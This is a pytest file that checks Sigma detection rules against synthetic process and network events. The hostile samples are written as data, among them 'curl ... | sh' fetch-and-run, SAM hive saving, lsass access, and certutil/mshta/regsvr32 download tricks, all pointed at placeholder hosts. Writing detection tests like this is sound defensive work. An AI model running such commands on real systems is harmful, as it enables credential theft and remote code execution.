"""The YAML shapes on the canonical-pattern pages load and find what the page says.

``tests/test_logsource_fields.py`` checks the field names. This file checks that
each shape is a rule pySigma accepts, that it matches an event of the behavior it
describes, and that it leaves an ordinary event of the same program alone. The
events are synthetic; they say nothing about noise on a real network.
"""
from __future__ import annotations

import re
import uuid
from pathlib import Path
from typing import Any

import pytest
import yaml
from sigma.collection import SigmaCollection

from scripts.sample_match_gate import rule_fires

PATTERNS = Path(__file__).resolve().parents[1] / "resources" / "canonical-patterns"
SYSTEM = "C:\\Windows\\System32\\"
POWERSHELL = SYSTEM + "WindowsPowerShell\\v1.0\\powershell.exe"
NODE = "C:\\Program Files\\nodejs\\node.exe"

# page -> one (matching events, ordinary events) pair per shape, correlations left out
EVENTS: dict[str, list[tuple[list[dict[str, Any]], list[dict[str, Any]]]]] = {
    "01": [
        (
            [
                {"Image": POWERSHELL, "CommandLine": "powershell -nop -enc QUJD"},
                {"Image": POWERSHELL, "CommandLine": "powershell -c $a='" + "QUJD" * 60 + "'"},
            ],
            [{"Image": POWERSHELL, "CommandLine": "powershell -ExecutionPolicy Bypass -File a.ps1"}],
        ),
        (
            [{"Image": "/usr/bin/bash", "CommandLine": "bash -c 'echo aWQ=|base64 -d'"}],
            [{"Image": "/usr/bin/bash", "CommandLine": "bash -c 'base64 file.bin'"}],
        ),
    ],
    "02": [
        (
            [{"TargetImage": SYSTEM + "lsass.exe", "GrantedAccess": "0x1010"}],
            [{"TargetImage": SYSTEM + "lsass.exe", "GrantedAccess": "0x1000"}],
        ),
        (
            [{"Image": SYSTEM + "reg.exe", "CommandLine": "reg save HKLM\\SAM s.hiv"}],
            [{"Image": SYSTEM + "reg.exe", "CommandLine": "reg save HKLM\\Software\\App a.hiv"}],
        ),
        ([{"EventID": 4625, "LogonType": 3}], [{"EventID": 4624, "LogonType": 3}]),
    ],
    "03": [
        (
            [
                {"Image": SYSTEM + "certutil.exe", "CommandLine": "certutil /urlcache -f http://a.test/b c"},
                {"Image": SYSTEM + "mshta.exe", "CommandLine": "mshta https://a.test/b.hta"},
                {"Image": SYSTEM + "regsvr32.exe", "CommandLine": "regsvr32 /i:a.sct scrobj.dll"},
                {"Image": SYSTEM + "rundll32.exe", "CommandLine": "rundll32 javascript:1"},
            ],
            [
                {"Image": SYSTEM + "certutil.exe", "CommandLine": "certutil -store my"},
                {"Image": SYSTEM + "mshta.exe", "CommandLine": "mshta C:\\App\\help.hta"},
                {"Image": SYSTEM + "regsvr32.exe", "CommandLine": "regsvr32 /s app.dll"},
                {"Image": SYSTEM + "rundll32.exe", "CommandLine": "rundll32 shell32.dll,Control_RunDLL"},
            ],
        )
    ],
    "04": [
        (
            [{"Image": POWERSHELL, "DestinationPort": 443}],
            [{"Image": NODE, "DestinationPort": 443}, {"Image": POWERSHELL, "DestinationPort": 5985}],
        ),
        (
            [{"Image": NODE, "QueryName": "Ab3" * 12 + ".t.example.com"}],
            [{"Image": NODE, "QueryName": "www.example.com"}],
        ),
    ],
    "05": [
        (
            [
                {"ParentImage": NODE, "Image": SYSTEM + "curl.exe"},
                {
                    "ParentImage": SYSTEM + "cmd.exe",
                    "ParentCommandLine": "C:\\Windows\\system32\\cmd.exe /d /s /c curl -O http://a.test/b",
                    "Image": SYSTEM + "curl.exe",
                },
            ],
            [{"ParentImage": SYSTEM + "cmd.exe", "ParentCommandLine": "cmd.exe", "Image": SYSTEM + "curl.exe"}],
        ),
        (
            [{"ParentImage": "/usr/bin/node", "CommandLine": "/bin/sh -c curl -s http://a.test/b | sh"}],
            [{"ParentImage": "/usr/bin/node", "CommandLine": "/bin/sh -c curl -o b http://a.test/b"}],
        ),
    ],
}


def _shapes(page: str) -> list[dict[str, Any]]:
    (path,) = PATTERNS.glob(f"{page}-*.md")
    blocks = re.findall(r"^```yaml\n(.*?)^```", path.read_text(encoding="utf-8"), re.M | re.S)
    return [doc for block in blocks for doc in yaml.safe_load_all(block) if doc]


@pytest.mark.parametrize("page", sorted(EVENTS))
def test_shape_loads_in_pysigma(page: str) -> None:
    documents = [{"title": "Shape", "id": str(uuid.uuid4()), **doc} for doc in _shapes(page)]
    collection = SigmaCollection.from_yaml(yaml.safe_dump_all(documents))

    assert len(collection.rules) == len(documents) > 0
    assert not collection.errors


@pytest.mark.parametrize("page", sorted(EVENTS))
def test_shape_matches_its_behavior_and_not_ordinary_use(page: str) -> None:
    shapes = [doc for doc in _shapes(page) if "detection" in doc]

    assert len(shapes) == len(EVENTS[page])
    for shape, (hostile, ordinary) in zip(shapes, EVENTS[page], strict=True):
        assert [event for event in hostile if not rule_fires(shape, event)] == []
        assert [event for event in ordinary if rule_fires(shape, event)] == []


def test_every_pattern_page_is_covered() -> None:
    assert {path.name[:2] for path in PATTERNS.glob("[0-9]*.md")} == set(EVENTS)
